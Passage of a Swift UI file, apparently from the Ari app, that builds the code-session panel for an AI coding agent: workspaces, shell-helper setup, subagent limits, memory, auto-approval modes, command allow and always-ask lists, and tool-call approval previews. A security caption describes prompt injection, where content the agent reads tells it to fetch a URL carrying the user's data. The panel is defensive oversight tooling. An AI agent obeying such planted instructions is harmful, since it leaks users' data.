//
//  CodeSessionView.swift
//  Ari
//
//  UI for managing code sessions — workspace selection, tool approval, session history
//  (macOS full UI + iOS CodeSessionView variant).
//  Supports multiple workspace directories per conversation.
//

import SwiftUI
#if os(iOS)
import UIKit
import UniformTypeIdentifiers
#endif

// MARK: - Number ticker (shared macOS + iOS)

/// +/- buttons + editable field. Reliable on macOS; binds to `@Published` ints.
struct CodeSessionNumberTicker: View {
    @Binding var value: Int
    let range: ClosedRange<Int>
    var step: Int = 1
    var width: CGFloat = 40

    var body: some View {
        HStack(spacing: 6) {
            Button {
                value = max(range.lowerBound, value - step)
            } label: {
                Image(systemName: "minus.circle.fill")
                    .font(.system(size: 18))
                    .foregroundStyle(value <= range.lowerBound ? Color.secondary.opacity(0.35) : Color.accentColor)
            }
            .buttonStyle(.plain)
            .disabled(value <= range.lowerBound)
            .help("Decrease")

            TextField(
                "",
                value: Binding(
                    get: { value },
                    set: { newVal in
                        value = min(range.upperBound, max(range.lowerBound, newVal))
                    }
                ),
                format: .number
            )
            #if os(macOS)
            .textFieldStyle(.roundedBorder)
            #endif
            .multilineTextAlignment(.center)
            .frame(width: width)
            .monospacedDigit()
            #if os(iOS)
            .keyboardType(.numberPad)
            #endif

            Button {
                value = min(range.upperBound, value + step)
            } label: {
                Image(systemName: "plus.circle.fill")
                    .font(.system(size: 18))
                    .foregroundStyle(value >= range.upperBound ? Color.secondary.opacity(0.35) : Color.accentColor)
            }
            .buttonStyle(.plain)
            .disabled(value >= range.upperBound)
            .help("Increase")
        }
    }
}

/// Cross-platform background color helper. SwiftUI lacks a unified
/// semantic-color API for window/control/text backgrounds, so we adapt per OS.
fileprivate enum AriBG {
    static var window: Color {
        #if os(macOS)
        return Color(NSColor.windowBackgroundColor)
        #else
        return Color(UIColor.systemBackground)
        #endif
    }
    static var control: Color {
        #if os(macOS)
        return Color(NSColor.controlBackgroundColor)
        #else
        return Color(UIColor.secondarySystemBackground)
        #endif
    }
    static var text: Color {
        #if os(macOS)
        return Color(NSColor.textBackgroundColor)
        #else
        return Color(UIColor.systemBackground)
        #endif
    }
}

#if os(macOS)

struct CodeSessionView: View {
    @ObservedObject var sessionManager = CodeSessionManager.shared
    @AppStorage(TerminalMirrorSettings.enabledKey) private var terminalMirrorEnabled = false
    @AppStorage(TerminalMirrorSettings.remoteResizeKey) private var terminalMirrorRemoteResize = false
    @ObservedObject var chatModel = ChatModel.shared
    @ObservedObject private var numericSettings = CodeSessionNumericSettings.shared
    @Environment(\.dismiss) var dismiss
    @State private var newWhitelistCommand = ""
    @State private var newDangerousCommand = ""
    @State private var expandedDiffIDs: Set<UUID> = []
    @State private var expandedToolResultIDs: Set<UUID> = []
    @State private var commandHistoryExpanded: Bool = true
    @State private var questionAnswers: [String] = []
    @State private var manualEditTarget: ManualEditTarget?
    @ObservedObject private var localServer = LocalHTTPServer.shared
    @ObservedObject private var browserManager = SandboxedBrowserManager.shared
    @State private var browserAddressBar: String = ""
    @State private var serverPortText: String = "0"
    @State private var browserExpanded: Bool = false
    /// Input field for adding a new trusted CDN host to the allow-list.
    @State private var newTrustedCDNHost: String = ""
    @State private var browserHeight: CGFloat = 360
    @State private var browserDragStartHeight: CGFloat? = nil
    @State private var showingGitSettings: Bool = false
    @ObservedObject private var gitIdentity = GitIdentityStore.shared
    @ObservedObject private var gitCreds = GitCredentialStore.shared

    var body: some View {
        VStack(spacing: 0) {
            // Header
            HStack {
                Text("Code Session")
                    .font(.title2)
                    .fontWeight(.semibold)

                Spacer()

                if sessionManager.isActive {
                    if sessionManager.currentIterationCount > 0 {
                        Text("Iter \(sessionManager.currentIterationCount)/\(CodeSessionManager.maxAgenticIterations)")
                            .font(.caption2)
                            .foregroundColor(sessionManager.isAtIterationLimit ? .red : .secondary)
                            .padding(.horizontal, 6)
                            .padding(.vertical, 2)
                            .background(sessionManager.isAtIterationLimit ? Color.red.opacity(0.1) : Color.secondary.opacity(0.1))
                            .cornerRadius(4)
                    }

                    if sessionManager.sessionMetrics.totalTokens > 0 {
                        Text("~\(formatTokenCount(sessionManager.sessionMetrics.totalTokens)) tok")
                            .font(.caption2)
                            .foregroundColor(.secondary)

                        if sessionManager.sessionMetrics.totalCost > 0.0001 {
                            Text(String(format: "~$%.4f", sessionManager.sessionMetrics.totalCost))
                                .font(.caption2)
                                .foregroundColor(.secondary)
                        }
                    }

                    HStack(spacing: 4) {
                        Circle()
                            .fill(Color.green)
                            .frame(width: 8, height: 8)
                        Text("Active")
                            .font(.caption)
                            .foregroundColor(.green)
                    }

                    if sessionManager.agenticLoopTask != nil {
                        Button {
                            sessionManager.stopAgenticLoop()
                        } label: {
                            HStack(spacing: 4) {
                                Image(systemName: "stop.fill")
                                    .font(.caption)
                                Text("Stop")
                                    .font(.caption)
                            }
                        }
                        .buttonStyle(.borderedProminent)
                        .tint(.red)
                        .keyboardShortcut(.cancelAction)
                    }
                }

                Button("Done") {
                    dismiss()
                }
                .buttonStyle(.borderedProminent)
                .keyboardShortcut(.defaultAction)
            }
            .padding()
            .background(Color(NSColor.windowBackgroundColor))

            Divider()

            ScrollView {
                VStack(spacing: 16) {
                    workspaceSection
                    if sessionManager.isActive {
                        localSandboxSection
                        subagentsWorktreesSection
                        securitySection
                        memorySection
                        gitSettingsSection
                        pendingApprovalsSection
                        // commandHistorySection (tool calls) and
                        // sandboxedBrowserSection (the browser + server
                        // controls + trusted-CDN editor) intentionally
                        // omitted here on macOS — both have dedicated
                        // panels in the chat-side sidebar now. Keeping
                        // them in two places confused users about which
                        // surface is authoritative.
                        skillsSection
                    }
                }
                .padding()
            }
        }
        .frame(minWidth: 550, idealWidth: 650, maxWidth: 750, minHeight: 450, idealHeight: 550)
        // Question modal — suspends the agentic loop until user answers
        .sheet(isPresented: Binding(
            get: { sessionManager.pendingQuestion != nil },
            set: { if !$0 {
                // User dismissed without answering — treat as cancel
                sessionManager.answerQuestion(sessionManager.pendingQuestion?.questions.map { _ in "cancelled" } ?? [])
            }}
        )) {
            if let q = sessionManager.pendingQuestion {
                AgentQuestionView(question: q) { answers in
                    sessionManager.answerQuestion(answers)
                }
            }
        }
        .sheet(item: $manualEditTarget) { target in
            ManualEditView(
                workspaceManager: target.workspaceManager,
                relativePath: target.relativePath
            )
        }
    }

    // MARK: - Workspace Section

    private var workspaceSection: some View {
        GroupBox {
            VStack(alignment: .leading, spacing: 12) {
                Label("Workspaces", systemImage: "folder.fill")
                    .font(.headline)

                if sessionManager.workspaceURLs.isEmpty {
                    Text("No workspace selected. Add a project folder to begin.")
                        .font(.caption)
                        .foregroundColor(.secondary)
                        .padding(.vertical, 4)
                } else {
                    ForEach(sessionManager.workspaceURLs, id: \.path) { url in
                        HStack {
                            Image(systemName: "folder.fill")
                                .foregroundColor(.accentColor)
                            Text(url.path)
                                .font(.system(.body, design: .monospaced))
                                .lineLimit(1)
                                .truncationMode(.middle)
                            Spacer()
                            Button {
                                openFileForManualEdit(in: url)
                            } label: {
                                Image(systemName: "pencil.line")
                                    .foregroundColor(.accentColor)
                            }
                            .buttonStyle(.plain)
                            .help("Edit a file in this workspace manually")
                            Button(action: {
                                sessionManager.removeWorkspace(url, chatModel: chatModel)
                            }) {
                                Image(systemName: "xmark.circle.fill")
                                    .foregroundColor(.secondary)
                            }
                            .buttonStyle(.plain)
                            .help("Remove this workspace")
                        }
                        .padding(8)
                        .background(Color(NSColor.controlBackgroundColor))
                        .cornerRadius(6)
                    }
                }

                HStack {
                    Button(action: {
                        if let convID = chatModel.current?.id {
                            sessionManager.selectWorkspace(for: convID, chatModel: chatModel)
                        }
                    }) {
                        Label("Add Workspace", systemImage: "folder.badge.plus")
                    }

                    Spacer()

                    if sessionManager.isActive {
                        Button(action: {
                            sessionManager.deactivateWorkspace(chatModel: chatModel)
                        }) {
                            Label("Deactivate", systemImage: "stop.circle")
                        }
                        .foregroundColor(.red)
                    } else if !sessionManager.workspaceURLs.isEmpty {
                        Button(action: {
                            sessionManager.activateSession(chatModel: chatModel)
                        }) {
                            Label("Activate", systemImage: "play.circle")
                        }
                        .foregroundColor(.green)
                    }
                }
            }
            .frame(maxWidth: .infinity, alignment: .leading)
        }
    }

    // MARK: - Local Sandbox

    private var localSandboxSection: some View {
        GroupBox {
            VStack(alignment: .leading, spacing: 10) {
                Label("Local Sandbox & Shell Helper", systemImage: "lock.shield.fill")
                    .font(.headline)

                Text("Code Sessions run on this device. macOS App Sandbox blocks normal shell — for reliable `echo`, `git`, `npm`, etc. install the optional Shell Helper (runs outside the App Sandbox).")
                    .font(.caption)
                    .foregroundColor(.secondary)
                    .fixedSize(horizontal: false, vertical: true)

                Picker("Mode", selection: Binding(
                    get: { sessionManager.sandboxMode },
                    set: { sessionManager.sandboxMode = $0 }
                )) {
                    ForEach(CodeSessionSandboxMode.allCases) { mode in
                        Text(mode.title).tag(mode)
                    }
                }
                .pickerStyle(.segmented)
                .onAppear { sessionManager.refreshShellHelperStatus() }

                Text(sessionManager.sandboxMode.subtitle)
                    .font(.caption)
                    .foregroundColor(.secondary)
                    .fixedSize(horizontal: false, vertical: true)

                HStack(spacing: 12) {
                    Label(
                        sessionManager.isShellHelperInstalled
                            ? "Helper: ready (v3 · PTY terminal)"
                            : (ShellExecutor.helperNeedsUpgrade ? "Helper: outdated — update required" : "Helper: not installed"),
                        systemImage: sessionManager.isShellHelperInstalled ? "checkmark.circle.fill" : "exclamationmark.triangle.fill"
                    )
                    .font(.caption2)
                    .foregroundColor(
                        sessionManager.isShellHelperInstalled ? .green
                            : .orange
                    )

                    if sessionManager.isShellHelperInstalled {
                        Label("Shell can run host CLIs", systemImage: "terminal.fill")
                            .font(.caption2)
                            .foregroundColor(.secondary)
                    }
                }

                // Always show how-to when helper is missing or outdated
                if !sessionManager.isShellHelperInstalled || ShellExecutor.helperNeedsUpgrade {
                    shellHelperSetupGuide
                } else {
                    Text("Shell Helper is installed. Terminal and agent `run_command` use it automatically. Re-run setup only if shell stops working.")
                        .font(.caption2)
                        .foregroundColor(.secondary)
                    Button {
                        Task { await sessionManager.setupShellHelper() }
                    } label: {
                        Label("Reinstall / update Shell Helper", systemImage: "arrow.clockwise")
                    }
                    .controlSize(.small)
                }

                Text("Isolation: App Sandbox · workspace bookmarks · path-confined files/git · Shell Helper for host CLI (when installed).")
                    .font(.caption2)
                    .foregroundColor(.secondary)
            }
            .frame(maxWidth: .infinity, alignment: .leading)
        }
    }

    /// Numbered walkthrough for installing the Application Scripts helper.
    private var shellHelperSetupGuide: some View {
        VStack(alignment: .leading, spacing: 8) {
            Text("How to set up Shell Helper (one-time)")
                .font(.subheadline.weight(.semibold))

            VStack(alignment: .leading, spacing: 6) {
                setupStep(1, "Click the button below — a macOS folder picker opens.")
                setupStep(2, "Do not browse away. Leave the pre-selected folder selected (it should end with Application Scripts/…Ari).")
                setupStep(3, "Click Open (or Grant Access). Ari writes exec.sh and term.sh into that folder.")
                setupStep(4, "Status above should show Helper: ready. Then press ▶ in the Terminal panel for a real shell, or type: which brew")
            }

            Text("Exact folder (macOS will open here):")
                .font(.caption2)
                .foregroundColor(.secondary)
            Text(shellHelperFolderDisplayPath)
                .font(.system(.caption2, design: .monospaced))
                .textSelection(.enabled)
                .padding(6)
                .frame(maxWidth: .infinity, alignment: .leading)
                .background(Color.secondary.opacity(0.08))
                .cornerRadius(4)

            Text("If the picker is empty or wrong: Go → Go to Folder… in Finder and paste the path above, then select that Ari folder and click Open.")
                .font(.caption2)
                .foregroundColor(.secondary)
                .fixedSize(horizontal: false, vertical: true)

            Button {
                Task { await sessionManager.setupShellHelper() }
            } label: {
                Label(
                    ShellExecutor.helperNeedsUpgrade
                        ? "Update Shell Helper now"
                        : "Setup Shell Helper now",
                    systemImage: "terminal.fill"
                )
                .frame(maxWidth: .infinity)
            }
            .buttonStyle(.borderedProminent)
            .controlSize(.regular)

            Text("Why: App Sandbox hides Homebrew and blocks most shells. The helper is a pair of tiny scripts Apple allows via Application Scripts: exec.sh runs one-shot commands with your login shell’s PATH, term.sh hosts a real PTY terminal.")
                .font(.caption2)
                .foregroundColor(.secondary)
                .fixedSize(horizontal: false, vertical: true)
        }
        .padding(10)
        .background(Color.orange.opacity(0.08))
        .cornerRadius(8)
        .overlay(
            RoundedRectangle(cornerRadius: 8)
                .stroke(Color.orange.opacity(0.25), lineWidth: 1)
        )
    }

    private func setupStep(_ n: Int, _ text: String) -> some View {
        HStack(alignment: .top, spacing: 8) {
            Text("\(n).")
                .font(.caption.weight(.bold))
                .foregroundColor(.orange)
                .frame(width: 16, alignment: .trailing)
            Text(text)
                .font(.caption)
                .fixedSize(horizontal: false, vertical: true)
        }
    }

    private var shellHelperFolderDisplayPath: String {
        let bundleId = Bundle.main.bundleIdentifier ?? "com.blaineam.Ari"
        if let url = try? FileManager.default.url(
            for: .applicationScriptsDirectory,
            in: .userDomainMask,
            appropriateFor: nil,
            create: false
        ) {
            return url.path
        }
        return "~/Library/Application Scripts/\(bundleId)"
    }

    // MARK: - Subagents & worktrees

    @ObservedObject private var subAgentRegistry = SubAgentRegistry.shared
    @State private var worktreeRefreshToken = 0

    private var subagentsWorktreesSection: some View {
        GroupBox {
            VStack(alignment: .leading, spacing: 8) {
                Label("Subagents & Worktrees", systemImage: "person.3.sequence")
                    .font(.headline)

                Text(SubAgentPreferences.setupWalkthrough)
                    .font(.caption)
                    .foregroundColor(.secondary)
                    .fixedSize(horizontal: false, vertical: true)

                Toggle("Prune agent worktrees when session deactivates", isOn: $numericSettings.pruneOnDeactivate)

                HStack {
                    Text("Max concurrent implement agents")
                        .font(.caption)
                    Spacer()
                    CodeSessionNumberTicker(
                        value: $numericSettings.maxImplement,
                        range: 1...SubAgentPreferences.maxImplementCap
                    )
                }
                HStack {
                    Text("Max concurrent research agents")
                        .font(.caption)
                    Spacer()
                    CodeSessionNumberTicker(
                        value: $numericSettings.maxResearch,
                        range: 1...SubAgentPreferences.maxResearchCap
                    )
                }
                Text("Default implement=2, research=4. Use − / + or type a number.")
                    .font(.caption2)
                    .foregroundColor(.secondary)

                // Live subagents
                let running = subAgentRegistry.active.filter { $0.status == .running }
                if !running.isEmpty {
                    Divider()
                    Text("Running").font(.caption.bold())
                    ForEach(running) { sub in
                        VStack(alignment: .leading, spacing: 2) {
                            HStack(spacing: 6) {
                                ProgressView().controlSize(.mini)
                                Text("\(sub.mode.rawValue): \(sub.description)")
                                    .font(.caption)
                                    .lineLimit(1)
                            }
                            if let tool = sub.currentTool {
                                Text("  \(tool) · iter \(sub.iteration)")
                                    .font(.caption2)
                                    .foregroundColor(.secondary)
                            }
                            ForEach(sub.steps.suffix(4)) { step in
                                Text("  \(step.success ? "✓" : "✗") \(step.tool) \(step.summary)")
                                    .font(.caption2)
                                    .foregroundColor(step.success ? .secondary : .red)
                                    .lineLimit(1)
                            }
                        }
                    }
                }

                // Ari worktrees on disk
                Divider()
                HStack {
                    Text("Agent worktrees").font(.caption.bold())
                    Spacer()
                    Button("Refresh") { worktreeRefreshToken += 1 }
                        .controlSize(.mini)
                }
                .id(worktreeRefreshToken)

                let trees: [GitService.WorktreeInfo] = {
                    _ = worktreeRefreshToken
                    guard let url = sessionManager.workspaceURLs.first else { return [] }
                    return (try? GitService.shared.listAriWorktrees(at: url)) ?? []
                }()

                if trees.isEmpty {
                    Text("None under .ari/worktrees/")
                        .font(.caption2)
                        .foregroundColor(.secondary)
                } else {
                    ForEach(trees, id: \.name) { info in
                        HStack(alignment: .top, spacing: 8) {
                            VStack(alignment: .leading, spacing: 2) {
                                Text(info.name).font(.caption.monospaced())
                                if let b = info.branch {
                                    Text(b).font(.caption2).foregroundColor(.secondary)
                                }
                            }
                            Spacer()
                            Button("Prune") {
                                Task {
                                    guard let url = sessionManager.workspaceURLs.first else { return }
                                    _ = try? GitService.shared.removeWorktree(at: url, name: info.name, force: true)
                                    worktreeRefreshToken += 1
                                }
                            }
                            .controlSize(.mini)
                            .buttonStyle(.bordered)
                        }
                    }
                }
            }
            .frame(maxWidth: .infinity, alignment: .leading)
        }
    }

    // MARK: - Cross-session Memory

    @ObservedObject private var memoryStore = SessionMemoryStore.shared
    @State private var newMemoryText: String = ""
    @State private var newMemoryScope: SessionMemoryEntry.Scope = .global

    private var memorySection: some View {
        GroupBox {
            VStack(alignment: .leading, spacing: 8) {
                Label("Cross-session Memory", systemImage: "brain.head.profile")
                    .font(.headline)

                Toggle("Enable memory", isOn: Binding(
                    get: { memoryStore.isEnabled },
                    set: { memoryStore.isEnabled = $0 }
                ))
                Toggle("Also use global memory in normal chat", isOn: Binding(
                    get: { memoryStore.injectIntoAllChats },
                    set: { memoryStore.injectIntoAllChats = $0 }
                ))
                .disabled(!memoryStore.isEnabled)

                Text("Durable notes the agent (or you) save across conversations and app restarts. Workspace memories only apply when that project is open. Never store secrets.")
                    .font(.caption)
                    .foregroundColor(.secondary)

                // Add manually
                HStack(spacing: 6) {
                    Picker("", selection: $newMemoryScope) {
                        Text("Global").tag(SessionMemoryEntry.Scope.global)
                        Text("Workspace").tag(SessionMemoryEntry.Scope.workspace)
                    }
                    .labelsHidden()
                    .frame(width: 110)
                    TextField("Remember…", text: $newMemoryText)
                        .textFieldStyle(.roundedBorder)
                        .onSubmit { addManualMemory() }
                    Button("Add") { addManualMemory() }
                        .disabled(newMemoryText.trimmingCharacters(in: .whitespacesAndNewlines).isEmpty)
                }

                let paths = sessionManager.workspaceURLs.map(\.path)
                let items = memoryStore.relevant(for: paths, limit: 50)
                if items.isEmpty {
                    Text("No memories yet.")
                        .font(.caption)
                        .foregroundColor(.secondary)
                } else {
                    ForEach(items) { entry in
                        HStack(alignment: .top, spacing: 6) {
                            VStack(alignment: .leading, spacing: 2) {
                                HStack(spacing: 4) {
                                    Text(SessionMemoryStore.shortID(entry.id))
                                        .font(.system(.caption2, design: .monospaced))
                                        .foregroundColor(.secondary)
                                    Text(entry.scope)
                                        .font(.caption2)
                                        .padding(.horizontal, 5)
                                        .padding(.vertical, 1)
                                        .background(entry.scopeEnum == .global ? Color.blue.opacity(0.15) : Color.green.opacity(0.15))
                                        .cornerRadius(3)
                                }
                                Text(entry.content)
                                    .font(.caption)
                                    .textSelection(.enabled)
                            }
                            Spacer(minLength: 4)
                            Button {
                                _ = memoryStore.delete(id: entry.id)
                            } label: {
                                Image(systemName: "trash")
                                    .font(.caption)
                                    .foregroundColor(.red)
                            }
                            .buttonStyle(.plain)
                            .help("Delete memory")
                        }
                        .padding(.vertical, 2)
                    }
                }

                HStack {
                    Button("Clear global") {
                        memoryStore.deleteAll(scope: .global)
                    }
                    .font(.caption)
                    Button("Clear workspace") {
                        memoryStore.deleteAll(scope: .workspace, workspacePath: sessionManager.workspaceURLs.first?.path)
                    }
                    .font(.caption)
                    .disabled(sessionManager.workspaceURLs.isEmpty)
                    Spacer()
                    Text("\(memoryStore.entries.count) total")
                        .font(.caption2)
                        .foregroundColor(.secondary)
                }
            }
            .frame(maxWidth: .infinity, alignment: .leading)
        }
    }

    private func addManualMemory() {
        let text = newMemoryText.trimmingCharacters(in: .whitespacesAndNewlines)
        guard !text.isEmpty else { return }
        let ws = newMemoryScope == .workspace ? sessionManager.workspaceURLs.first?.path : nil
        if newMemoryScope == .workspace && ws == nil { return }
        _ = memoryStore.add(content: text, scope: newMemoryScope, workspacePath: ws, source: "user")
        newMemoryText = ""
    }

    // MARK: - Security Section

    private var securitySection: some View {
        GroupBox {
            VStack(alignment: .leading, spacing: 8) {
                Label("Security", systemImage: "lock.shield")
                    .font(.headline)

                // Claude-style Auto Mode (primary control)
                VStack(alignment: .leading, spacing: 4) {
                    Text("Auto Mode")
                        .font(.subheadline)
                        .fontWeight(.medium)
                    Picker("Auto Mode", selection: Binding(
                        get: { sessionManager.autoMode },
                        set: { sessionManager.autoMode = $0 }
                    )) {
                        ForEach(CodeSessionAutoMode.allCases) { mode in
                            Text(mode.title).tag(mode)
                        }
                    }
                    .pickerStyle(.segmented)
                    .labelsHidden()

                    Text(sessionManager.autoMode.subtitle)
                        .font(.caption)
                        .foregroundColor(.secondary)
                        .fixedSize(horizontal: false, vertical: true)
                }

                Divider()

                GitTrustSwitch()

                Divider()

                if sessionManager.autoMode == .off {
                    Toggle("Auto-approve reads, web search and page fetches", isOn: Binding(
                        get: { sessionManager.autoApproveReads },
                        set: { sessionManager.autoApproveReads = $0 }
                    ))
                    Text("A page or file the agent reads can tell it to fetch a web address that carries your data. Turn this off for projects and pages you do not trust.")
                        .font(.caption2)
                        .foregroundColor(.secondary)

                    Toggle("Auto-approve file writes & edits within workspace", isOn: Binding(
                        get: { sessionManager.autoApproveWorkspaceEdits },
                        set: { sessionManager.autoApproveWorkspaceEdits = $0 }
                    ))

                    Toggle("Auto-approve safe read-only shell commands", isOn: Binding(
                        get: { sessionManager.autoApproveReadCommands },
                        set: { sessionManager.autoApproveReadCommands = $0 }
                    ))

                    Text("With Auto Mode Off, only these toggles apply. Switch to Smart Auto for Claude-style safety-checked approval of workspace edits, local git, builds/tests, and reads — without auto-running force push, sudo, rm, network installs, browser scripts, or MCP.")
                        .font(.caption)
                        .foregroundColor(.secondary)
                } else {
                    Label {
                        Text(sessionManager.autoMode == .smart
                             ? "Safety verifier is active. Dangerous patterns always ask."
                             : "Full Auto is active. Force/destructive ops and MCP still ask.")
                            .font(.caption)
                    } icon: {
                        Image(systemName: "checkmark.shield.fill")
                            .foregroundColor(.green)
                    }
                    .foregroundColor(.secondary)
                }

                Toggle("Run diagnostics after edits (type-check/build)", isOn: Binding(
                    get: { sessionManager.autoDiagnostics },
                    set: { sessionManager.autoDiagnostics = $0 }
                ))

                Toggle("Auto-format after edits (gofmt, prettier, rustfmt, etc.)", isOn: Binding(
                    get: { sessionManager.autoFormat },
                    set: { sessionManager.autoFormat = $0 }
                ))

                Text("Diagnostics run a type-check or build after each file edit. Auto-format runs the language's formatter after each write or edit.")
                    .font(.caption)
                    .foregroundColor(.secondary)

                Divider()

                #if os(macOS)
                Toggle("Mirror terminals to my other devices", isOn: $terminalMirrorEnabled)
                Toggle("Let remote viewers resize (grow to the larger view)", isOn: $terminalMirrorRemoteResize)
                    .disabled(!terminalMirrorEnabled)
                Text("Streams this Mac's interactive terminal tabs to your iPhone/iPad over Remote Dispatch (LAN first, iCloud when away) and accepts keystrokes back. Everything on those screens is sent; off by default. Without the resize option, remote viewers follow this Mac's terminal size.")
                    .font(.caption)
                    .foregroundColor(.secondary)

                Divider()
                #endif

                // Max agentic iterations
                HStack {
                    Text("Max tool-call iterations")
                        .font(.subheadline)
                    Spacer()
                    CodeSessionNumberTicker(
                        value: $numericSettings.maxAgenticIterations,
                        range: 10...500,
                        step: 10,
                        width: 48
                    )
                }
                Text("How many tool calls the agentic loop can make per message before pausing and asking you to continue. Increase for large refactors; lower to keep sessions shorter. (−/+ steps by 10, or type a number.)")
                    .font(.caption)
                    .foregroundColor(.secondary)

                Divider()

                // Whitelisted commands
                HStack {
                    Text("Auto-Approved Commands")
                        .font(.subheadline)
                        .fontWeight(.medium)
                    Spacer()
                    Button("Reset Defaults") {
                        sessionManager.resetCommandLists()
                    }
                    .font(.caption)
                    .foregroundColor(.secondary)
                }

                Text("These commands run without asking. Click \u{2715} to remove.")
                    .font(.caption)
                    .foregroundColor(.secondary)

                commandTagsView(
                    commands: sessionManager.whitelistedCommands,
                    tagColor: .green,
                    onRemove: { sessionManager.removeFromWhitelist($0) }
                )

                HStack {
                    TextField("Add command...", text: $newWhitelistCommand)
                        .textFieldStyle(.roundedBorder)
                        .font(.system(.caption, design: .monospaced))
                        .frame(maxWidth: 180)
                        .onSubmit {
                            guard !newWhitelistCommand.isEmpty else { return }
                            sessionManager.addToWhitelist(newWhitelistCommand)
                            newWhitelistCommand = ""
                        }
                    Button("Add") {
                        guard !newWhitelistCommand.isEmpty else { return }
                        sessionManager.addToWhitelist(newWhitelistCommand)
                        newWhitelistCommand = ""
                    }
                    .disabled(newWhitelistCommand.isEmpty)
                }

                Divider()

                // Dangerous commands
                Text("Always-Ask Commands")
                    .font(.subheadline)
                    .fontWeight(.medium)

                Text("These commands always require per-use approval, even if whitelisted.")
                    .font(.caption)
                    .foregroundColor(.secondary)

                commandTagsView(
                    commands: sessionManager.dangerousCommands,
                    tagColor: .red,
                    onRemove: { sessionManager.removeDangerous($0) }
                )

                HStack {
                    TextField("Add command...", text: $newDangerousCommand)
                        .textFieldStyle(.roundedBorder)
                        .font(.system(.caption, design: .monospaced))
                        .frame(maxWidth: 180)
                        .onSubmit {
                            guard !newDangerousCommand.isEmpty else { return }
                            sessionManager.addToDangerous(newDangerousCommand)
                            newDangerousCommand = ""
                        }
                    Button("Add") {
                        guard !newDangerousCommand.isEmpty else { return }
                        sessionManager.addToDangerous(newDangerousCommand)
                        newDangerousCommand = ""
                    }
                    .disabled(newDangerousCommand.isEmpty)
                }
            }
            .frame(maxWidth: .infinity, alignment: .leading)
        }
    }

    /// Flowing tag grid for command lists
    private func commandTagsView(commands: [String], tagColor: Color, onRemove: @escaping (String) -> Void) -> some View {
        let layout = FlowLayout(spacing: 4)
        return layout {
            ForEach(commands, id: \.self) { cmd in
                HStack(spacing: 3) {
                    Text(cmd)
                        .font(.system(.caption2, design: .monospaced))
                    Button(action: { onRemove(cmd) }) {
                        Image(systemName: "xmark")
                            .font(.system(size: 8, weight: .bold))
                    }
                    .buttonStyle(.plain)
                }
                .padding(.horizontal, 6)
                .padding(.vertical, 3)
                .background(tagColor.opacity(0.12))
                .foregroundColor(tagColor)
                .cornerRadius(4)
            }
        }
    }

    // MARK: - Pending Approvals Section

    @ViewBuilder
    private var pendingApprovalsSection: some View {
        if !sessionManager.pendingToolCalls.isEmpty {
            GroupBox {
                VStack(alignment: .leading, spacing: 8) {
                    Label("Pending Approvals (\(sessionManager.pendingToolCalls.filter { $0.status == .pending }.count))", systemImage: "exclamationmark.shield")
                        .font(.headline)
                        .foregroundColor(.orange)

                    ForEach(sessionManager.pendingToolCalls.filter { $0.status == .pending }) { call in
                        toolCallRow(call)
                    }
                }
                .frame(maxWidth: .infinity, alignment: .leading)
            }
        }
    }

    private func toolCallRow(_ call: ToolCall) -> some View {
        VStack(alignment: .leading, spacing: 6) {
            HStack {
                Image(systemName: toolIcon(for: call.tool))
                    .foregroundColor(.orange)
                Text(call.description)
                    .font(.system(.body, design: .monospaced))
                Spacer()
            }

            if let note = call.safetyNote, !note.isEmpty {
                Label(note, systemImage: "shield.lefthalf.filled")
                    .font(.caption)
                    .foregroundColor(.secondary)
                    .fixedSize(horizontal: false, vertical: true)
            }

            if let path = call.parameters["path"] {
                Text("Path: \(path)")
                    .font(.caption)
                    .foregroundColor(.secondary)
            }
            if let command = call.parameters["command"] {
                Text("$ \(command)")
                    .font(.system(.caption, design: .monospaced))
                    .foregroundColor(.secondary)
            }
            if let query = call.parameters["query"] {
                Text("Query: \(query)")
                    .font(.caption)
                    .foregroundColor(.secondary)
            }
            if let url = call.parameters["url"] {
                Text("URL: \(url)")
                    .font(.caption)
                    .foregroundColor(.secondary)
                    .textSelection(.enabled)
            }
            if let content = call.parameters["content"] {
                ApprovalPayloadView(title: "Content to write", text: content)
            }
            // Everything a patch writes (new text of every change), not just the file names.
            if call.tool == "patch", let changes = call.parameters["changes"] {
                ApprovalPayloadView(title: "Patch changes", text: changes)
            }

            // Diff preview for edit_file — show search → replace
            if call.tool == "edit_file",
               let search = call.parameters["search"],
               let replace = call.parameters["replace"] {
                DisclosureGroup(
                    isExpanded: Binding(
                        get: { expandedDiffIDs.contains(call.id) },
                        set: { if $0 { expandedDiffIDs.insert(call.id) } else { expandedDiffIDs.remove(call.id) } }
                    ),
                    content: {
                        VStack(alignment: .leading, spacing: 4) {
                            Text("BEFORE:")
                                .font(.system(.caption2, design: .monospaced))
                                .foregroundColor(.red)
                                .fontWeight(.semibold)
                            Text(search.prefix(600) + (search.count > 600 ? "\n..." : ""))
                                .font(.system(.caption2, design: .monospaced))
                                .foregroundColor(.red.opacity(0.85))
                                .padding(6)
                                .frame(maxWidth: .infinity, alignment: .leading)
                                .background(Color.red.opacity(0.05))
                                .cornerRadius(4)

                            Text("AFTER:")
                                .font(.system(.caption2, design: .monospaced))
                                .foregroundColor(.green)
                                .fontWeight(.semibold)
                            Text(replace.prefix(600) + (replace.count > 600 ? "\n..." : ""))
                                .font(.system(.caption2, design: .monospaced))
                                .foregroundColor(.green.opacity(0.85))
                                .padding(6)
                                .frame(maxWidth: .infinity, alignment: .leading)
                                .background(Color.green.opacity(0.05))
                                .cornerRadius(4)
                        }
                        .padding(.top, 4)
                    },
                    label: {
                        Text("Show diff preview")
                            .font(.caption)
                            .foregroundColor(.accentColor)
                    }
                )
            }

            // Patch preview — show list of files being changed
            if call.tool == "patch", let changesJSON = call.parameters["changes"],
               let data = changesJSON.data(using: .utf8),
               let changes = try? JSONSerialization.jsonObject(with: data) as? [[String: Any]] {
                VStack(alignment: .leading, spacing: 2) {
                    Text("Files to patch:")
                        .font(.caption)
                        .foregroundColor(.secondary)
                    // Renames and deletes are spelled out with their destination.
                    ForEach(changes.compactMap { change -> String? in
                        guard let path = change["path"] as? String else { return nil }
                        let type = (change["type"] as? String) ?? "edit"
                        if let np = change["new_path"] as? String { return "\(type): \(path) → \(np)" }
                        return type == "edit" ? path : "\(type): \(path)"
                    }, id: \.self) { path in
                        HStack(spacing: 4) {
                            Image(systemName: "pencil.circle.fill")
                                .font(.caption2)
                                .foregroundColor(.orange)
                            Text(path)
                                .font(.system(.caption2, design: .monospaced))
                        }
                    }
                }
                .padding(6)
                .background(Color.orange.opacity(0.05))
                .cornerRadius(4)
            }

            multieditPreview(for: call)

            // Everything else the call carries (text typed into a terminal, JS, a replacement, a rename target, a
            // message), in full; the keys shown completely above are skipped.
